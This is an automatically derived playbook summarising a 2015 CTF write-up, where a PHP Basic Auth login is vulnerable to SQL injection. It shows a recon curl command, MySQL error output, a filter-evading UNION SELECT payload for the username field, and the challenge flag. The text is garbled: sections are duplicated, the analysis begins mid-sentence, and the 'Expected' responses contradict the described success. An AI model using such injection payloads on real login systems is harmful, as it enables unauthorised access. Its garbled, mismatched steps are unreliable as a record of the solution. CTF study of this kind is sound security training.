# Cyber Security Challenge 2015: NSA

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B5C0B66EB5483FB6`
> Repository: ctfs/write-ups-2015
> Original path: cyber-security-challenge-2015/web-application-security/nsa/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/cyber-security-challenge-2015/web-application-security/nsa/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Cyber Security Challenge 2015
**Difficulty:** 

## Description

Category: Web Application Security Points: 50 Description: We heard rumors that the website below is owned by the NSA. There doesn’t seem to be much to it though… Maybe it’s just a placeholder? URL: {target_ip}:20005

## Concept

Category: Web Application Security Points: 50 Description: We heard rumors that the website below is owned by the NSA. There doesn’t seem to be much to it though… Maybe it’s just a placeholder? URL: {target_ip}:20005

## Objective

Reproduce the documented solution for Cyber Security Challenge 2015: NSA and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)

## Tools

curl, file

## Phases

### analysis: Write-up

uses basic access authentication and prompts for a username and password. Although basic access is usually implemented by a .htaccess file, it can just as easily be implemented in PHP by using the correct headers. This basic access is vulnerable to a SQL injection attack. When submitting "' as the value for the login and password, the server returns the following response: The webserver returns Congratulations! The flag is basic_auth_is_sooo_last_century

```bash
curl 'http://{target_ip}:20005/robots.txt'
# robots.txt for Nviso Realm

User-agent: *
Disallow: /css
Disallow: /js
Disallow: /imgs
```

**Expected:** HTTP/1.1 401 Unauthorized
Date: Mon, 16 Mar 2015 10:38:03 GMT
Server: Apache/2.2.22 (Debian)
X-Powered-By: PHP/5.4.36-0+deb7u3
WWW-Authenticate: Basic realm="Nviso Realm"
Pragma: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '"''' at line 1
Vary: Accept-Encoding
Content-Length: 13
Content-Type: text/html

Access Denied

### analysis: Write-up (command 2)

uses basic access authentication and prompts for a username and password. Although basic access is usually implemented by a .htaccess file, it can just as easily be implemented in PHP by using the correct headers. This basic access is vulnerable to a SQL injection attack. When submitting "' as the value for the login and password, the server returns the following response: The webserver returns Congratulations! The flag is basic_auth_is_sooo_last_century

Documented artifact:
usr: ' UN=IO=N SEL=ECT * FR=OM usorers; # '
pwd: '

**Expected:** HTTP/1.1 401 Unauthorized
Date: Mon, 16 Mar 2015 10:38:03 GMT
Server: Apache/2.2.22 (Debian)
X-Powered-By: PHP/5.4.36-0+deb7u3
WWW-Authenticate: Basic realm="Nviso Realm"
Pragma: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '"''' at line 1
Vary: Accept-Encoding
Content-Length: 13
Content-Type: text/html

Access Denied

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `cyber-security-challenge-2015/web-application-security/nsa/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/cyber-security-challenge-2015/web-application-security/nsa/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
